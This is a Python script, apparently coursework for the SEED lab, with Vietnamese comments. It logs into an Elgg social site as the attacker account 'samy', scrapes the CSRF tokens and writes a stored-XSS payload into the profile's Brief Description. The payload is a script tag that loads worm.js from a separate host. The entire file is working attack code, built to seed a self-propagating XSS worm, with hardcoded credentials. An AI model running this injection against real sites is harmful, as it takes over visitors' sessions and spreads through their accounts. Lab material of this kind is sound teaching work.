#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Cài payload vào Brief Description của samy trên lab SEED.

Chỉ chạy khi `www.seed-server.com` đã trỏ về lab Docker cục bộ.

    python experiments/worm_seed/tools/seed.py
    python experiments/worm_seed/tools/seed.py --check
"""

import re
import sys

import requests

if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")

BASE = "http://www.seed-server.com:8080"
ATTACKER_USER = "samy"
ATTACKER_PASS = "seedsamy"
MSV = "23001913"
WORM_URL = "http://127.0.0.1:8000/worm.js"

PAYLOAD = '<script src="%s"></script>' % WORM_URL
HACK_MSG = "Tài khoản này đã bị Hack bởi %s" % MSV

session = requests.Session()
session.headers["User-Agent"] = "seed-xss-worm-lab/1.0"


def hidden(html, name):
    match = re.search(r'name="%s"[^>]*value="([^"]*)"' % re.escape(name), html)
    return match.group(1) if match else None


def login():
    r = session.get(BASE + "/login", timeout=15)
    r.raise_for_status()
    ts = hidden(r.text, "__elgg_ts")
    token = hidden(r.text, "__elgg_token")
    if not ts or not token:
        raise RuntimeError("Không đọc được token trên trang /login")

    r = session.post(
        BASE + "/action/login",
        data={
            "__elgg_ts": ts,
            "__elgg_token": token,
            "username": ATTACKER_USER,
            "password": ATTACKER_PASS,
            "persistent": "1",
        },
        timeout=15,
    )
    r.raise_for_status()
    print("[+] Đăng nhập: %s" % ATTACKER_USER)


def edit_context():
    r = session.get(BASE + "/profile/%s/edit" % ATTACKER_USER, timeout=15)
    r.raise_for_status()
    ts = hidden(r.text, "__elgg_ts")
    token = hidden(r.text, "__elgg_token")
    guid = hidden(r.text, "guid")
    if not ts or not token or not guid:
        raise RuntimeError("Thiếu token/guid trong trang sửa hồ sơ")
    return ts, token, guid


def verify():
    r = session.get(BASE + "/profile/%s" % ATTACKER_USER, timeout=15)
    r.raise_for_status()
    has_payload = PAYLOAD in r.text
    has_hack = HACK_MSG in r.text
    print("[=] Độ dài payload: %d / 250 ký tự" % len(PAYLOAD))
    print("[=] Brief Description chứa payload : %s" % ("CÓ" if has_payload else "CHƯA"))
    print("[=] About me của samy bị đổi       : %s (đúng: KHÔNG)"
          % ("CÓ" if has_hack else "KHÔNG"))
    return has_payload and not has_hack


def main():
    print("[=] Lab        : %s" % BASE)
    print("[=] Worm URL   : %s" % WORM_URL)
    print("[=] Payload    : %s" % PAYLOAD)
    if len(PAYLOAD) > 250:
        sys.exit("[-] Payload vượt quá 250 ký tự.")

    if "--check" not in sys.argv:
        login()
        ts, token, guid = edit_context()
        print("[+] GUID của tài khoản tấn công: %s" % guid)
        r = session.post(
            BASE + "/action/profile/edit",
            data={
                "guid": guid,
                "briefdescription": PAYLOAD,
                "accesslevel[briefdescription]": "2",
                "__elgg_ts": ts,
                "__elgg_token": token,
            },
            timeout=15,
        )
        r.raise_for_status()
        print("[+] Đã gửi action profile/edit (HTTP %s)" % r.status_code)

    ok = verify()
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
